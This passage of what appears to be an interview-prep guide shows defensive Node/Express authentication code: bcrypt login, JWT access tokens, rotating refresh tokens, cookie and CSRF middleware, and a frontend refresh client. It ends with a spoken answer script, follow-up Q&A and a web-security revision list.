  return jwt.sign({ sub: String(user.id), role: user.role }, env.JWT_SECRET,
    { algorithm: 'HS256', expiresIn: ACCESS_TTL_SEC, issuer: 'shop-api', audience: 'shop-web' });
}

async function issueRefreshToken(userId, familyId = randomUUID(), db = pool) {
  const token = randomBytes(32).toString('base64url');                   // 256-bit opaque token
  await db.query(
    `INSERT INTO refresh_tokens (user_id, token_hash, family_id, expires_at)
     VALUES ($1, $2, $3, $4)`,
    [userId, sha256(token), familyId, new Date(Date.now() + REFRESH_TTL_MS)]);
  return token;
}

export const authService = {
  async register({ email, password, name }) {
    const passwordHash = await bcrypt.hash(password, BCRYPT_COST);
    try {
      const { rows } = await pool.query(
        `INSERT INTO users (email, password_hash) VALUES (LOWER($1), $2) RETURNING id, email, role`,
        [email, passwordHash]);
      // enqueue verification email job here (token emailed, stored hashed, expires in 24h)
      return rows[0];
    } catch (e) {
      if (e.code === '23505') throw new AppError(409, 'Email already registered');
      // (Privacy-sensitive apps: always respond "check your email" to avoid account enumeration)
      throw e;
    }
  },

  async login({ email, password }) {
    const { rows } = await pool.query(
      'SELECT id, email, role, password_hash FROM users WHERE email = LOWER($1)', [email]);
    const user = rows[0];
    const ok = await bcrypt.compare(password, user?.password_hash ?? DUMMY_HASH); // same timing either way
    if (!user || !ok) throw new AppError(401, 'Invalid email or password');
    return {
      user: { id: user.id, email: user.email, role: user.role },
      accessToken: signAccessToken(user),
      refreshToken: await issueRefreshToken(user.id),
    };
  },

  async refresh(presentedToken) {
    if (!presentedToken) throw new AppError(401, 'No refresh token');
    const client = await pool.connect();
    try {
      await client.query('BEGIN');
      const { rows } = await client.query(
        `SELECT rt.*, u.role FROM refresh_tokens rt JOIN users u ON u.id = rt.user_id
          WHERE rt.token_hash = $1 FOR UPDATE`, [sha256(presentedToken)]);
      const rt = rows[0];
      if (!rt || rt.revoked_at || rt.expires_at < new Date()) throw new AppError(401, 'Invalid refresh token');

      if (rt.used_at) {                                                  // 🚨 REUSE → likely stolen
        await client.query('UPDATE refresh_tokens SET revoked_at = now() WHERE family_id = $1', [rt.family_id]);
        await client.query('COMMIT');
        throw new AppError(401, 'Refresh token reuse detected');
      }

      await client.query('UPDATE refresh_tokens SET used_at = now() WHERE id = $1', [rt.id]);   // ROTATE
      const refreshToken = await issueRefreshToken(rt.user_id, rt.family_id, client);
      await client.query('COMMIT');
      return { accessToken: signAccessToken({ id: rt.user_id, role: rt.role }), refreshToken };
    } catch (e) {
      await client.query('ROLLBACK').catch(() => {});
      throw e;
    } finally {
      client.release();
    }
  },

  async logout(presentedToken) {
    if (!presentedToken) return;
    await pool.query(
      `UPDATE refresh_tokens SET revoked_at = now()
        WHERE family_id = (SELECT family_id FROM refresh_tokens WHERE token_hash = $1)`,
      [sha256(presentedToken)]);
  },
};
```

### `auth.routes.js` + cookie helpers + middleware
```js
const isProd = env.NODE_ENV === 'production';
const accessCookie  = { httpOnly: true, secure: isProd, sameSite: 'lax',    path: '/',         maxAge: 15 * 60 * 1000 };
const refreshCookie = { httpOnly: true, secure: isProd, sameSite: 'strict', path: '/api/v1/auth', maxAge: 7 * 24 * 3600 * 1000 };

const registerBody = z.object({
  email: z.string().email().max(255),
  password: z.string().min(8).max(72),                 // bcrypt 72-byte limit; check breached-password list too
  name: z.string().trim().min(1).max(100),
}).strict();
const loginBody = z.object({ email: z.string().email(), password: z.string().min(1).max(72) }).strict();

const loginLimiter = rateLimit({ windowMs: 15 * 60_000, limit: 5,
  keyGenerator: (req) => `${req.ip}:${String(req.body?.email).toLowerCase()}`, store: redisStore });

router.post('/register', validate({ body: registerBody }), async (req, res) => {
  const user = await authService.register(req.validated.body);
  res.status(201).json({ id: user.id, email: user.email });
});

router.post('/login', loginLimiter, validate({ body: loginBody }), async (req, res) => {
  const { user, accessToken, refreshToken } = await authService.login(req.validated.body);
  res.cookie('access_token', accessToken, accessCookie)
     .cookie('refresh_token', refreshToken, refreshCookie)
     .json({ user });                                            // tokens NOT in the body
});

router.post('/refresh', async (req, res) => {
  const { accessToken, refreshToken } = await authService.refresh(req.cookies.refresh_token);
  res.cookie('access_token', accessToken, accessCookie)
     .cookie('refresh_token', refreshToken, refreshCookie)
     .status(204).end();
});

router.post('/logout', async (req, res) => {
  await authService.logout(req.cookies.refresh_token);
  res.clearCookie('access_token', { path: '/' })
     .clearCookie('refresh_token', { path: '/api/v1/auth' })
     .status(204).end();
});

router.get('/me', authenticate, async (req, res) => res.json(await userService.getProfile(req.user.id)));

// middlewares/authenticate.js
export function authenticate(req, res, next) {
  const token = req.cookies.access_token ?? req.headers.authorization?.replace(/^Bearer /, '');
  if (!token) return next(new AppError(401, 'Not authenticated'));
  try {
    const p = jwt.verify(token, env.JWT_SECRET, { algorithms: ['HS256'], issuer: 'shop-api', audience: 'shop-web' });
    req.user = { id: Number(p.sub), role: p.role };
    next();
  } catch (e) {
    next(new AppError(401, e.name === 'TokenExpiredError' ? 'Token expired' : 'Invalid token'));
  }
}

// CSRF defence-in-depth for cookie auth: reject cross-site state-changing requests
export function verifyOrigin(req, res, next) {
  if (['GET', 'HEAD', 'OPTIONS'].includes(req.method)) return next();
  const origin = req.get('origin');
  if (origin && !ALLOWED_ORIGINS.has(origin)) return next(new AppError(403, 'Bad origin'));
  next();
}
```

### Frontend: silent refresh in the API client
```js
let refreshing = null;                                         // de-duplicate concurrent refreshes
export async function api(path, opts = {}) {
  let res = await fetch(`/api/v1${path}`, { ...opts, credentials: 'include' });
  if (res.status === 401 && !opts._retried && path !== '/auth/refresh') {
    refreshing ??= fetch('/api/v1/auth/refresh', { method: 'POST', credentials: 'include' })
                     .finally(() => { refreshing = null; });
    const r = await refreshing;
    if (r.ok) return api(path, { ...opts, _retried: true });   // retry once with the new cookie
    window.dispatchEvent(new Event('auth:logout'));             // AuthProvider clears user → /login
  }
  return res;
}
```

### Other flows to mention
- **Email verification:** random token emailed (stored **hashed**, 24 h expiry, single use) → `GET /verify?token=` → set `email_verified_at`.
- **Forgot password:** always respond "If that email exists, we've sent a link" (no enumeration); token hashed, 15–60 min expiry, single use; on reset → hash new password, **revoke all refresh tokens**, notify user by email.
- **Change password / role change:** revoke refresh token families; access tokens die within 15 min.
- **MFA:** TOTP (authenticator app) or WebAuthn/passkeys for admins.
- **Audit logging:** log logins, failures, password changes (without secrets).

### 🗣️ What to say (secure auth design, ~90 s)
"Registration validates input with a schema, hashes the password with bcrypt at cost 12, or Argon2id, and stores it with a case-insensitive unique email index, returning 409 on duplicates. Login is rate-limited per IP and email in Redis, looks the user up, and always runs a bcrypt compare, against a dummy hash if the email doesn't exist, so timing doesn't reveal which emails are registered, and returns one generic error. On success I issue a 15-minute JWT access token with a pinned algorithm, issuer, and audience, and a random 256-bit refresh token stored hashed in the database with a family ID. Both go into HttpOnly, Secure, SameSite cookies, with the refresh cookie scoped to the auth path, so JavaScript never touches tokens. Protected routes verify the JWT in middleware, then check permissions and ownership. When the access token expires, the client calls refresh once; refresh tokens rotate on every use, and reuse of an old one revokes the whole family. Logout revokes the family and clears cookies. Around it: HTTPS with HSTS, helmet's security headers including CSP, CORS whitelisting our origin, an Origin check for CSRF defence in depth, and secrets from a secrets manager."

### ↪️ Follow-ups
- **Q: Why not store the JWT in localStorage?** Any XSS can read and exfiltrate it; an HttpOnly cookie can't be read by JS.
- **Q: How do you log out a user everywhere?** Revoke all their refresh token families (and optionally keep a short-lived access-token denylist by `jti`/user version in Redis for immediate effect).
- **Q: Their role was changed to non-admin, but their JWT still says admin.** Short access TTL limits it; for critical permissions, check role from the DB/cache, or embed a `tokenVersion` and bump it on changes.
- **Q: Mobile app?** Same backend; the app stores the refresh token in secure OS storage (Keychain/Keystore) and sends the access token in an `Authorization` header.

---

## ⚡ Security Quick Revision
- AuthN = who (401); AuthZ = what (403). Always check ownership (IDOR).
- Passwords: bcrypt/Argon2id, unique salt, cost factor, constant-time compare, generic errors.
- JWT = header.payload.signature, base64url, **signed not encrypted**. Pin `alg`, verify `exp/iss/aud`.
- Access token short (15 min, stateless); refresh token long, opaque, hashed in DB, **rotated**, reuse → revoke family.
- Cookies: **HttpOnly** (no JS), **Secure** (HTTPS), **SameSite** Lax/Strict (CSRF). Avoid localStorage for tokens.
- Sessions = stateful + instant revoke; JWT = stateless + hard revoke. Hybrid is common.
- OAuth 2.0 = delegated authorization; OIDC = login (ID token). Use Authorization Code + PKCE.
- XSS: script runs in your origin → escape (React), DOMPurify, CSP, HttpOnly, validate URLs.
- CSRF: auto-sent cookies from another site → SameSite, CSRF tokens, Origin check, no GET mutations.
- SQLi: parameterized queries, whitelist identifiers, least privilege. NoSQL injection: type-validate (no objects), sanitizeFilter.
- Clickjacking: `frame-ancestors 'none'` / X-Frame-Options. Brute force: rate limit IP+account, MFA, CAPTCHA.
- Validate input, encode output, allow-lists. HTTPS + HSTS. Secrets in a manager, never in git or frontend.
